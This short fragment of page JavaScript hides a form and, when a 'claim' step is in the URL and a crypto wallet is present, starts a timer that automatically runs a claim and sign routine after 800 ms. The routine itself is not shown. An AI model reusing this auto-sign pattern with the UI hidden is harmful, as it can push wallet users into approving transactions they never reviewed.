    if (params.get("step") !== "claim" || !inWallet()) return;
    form.hidden = true;
    autoSignTimer = setTimeout(runClaim, 800);
  });
})();
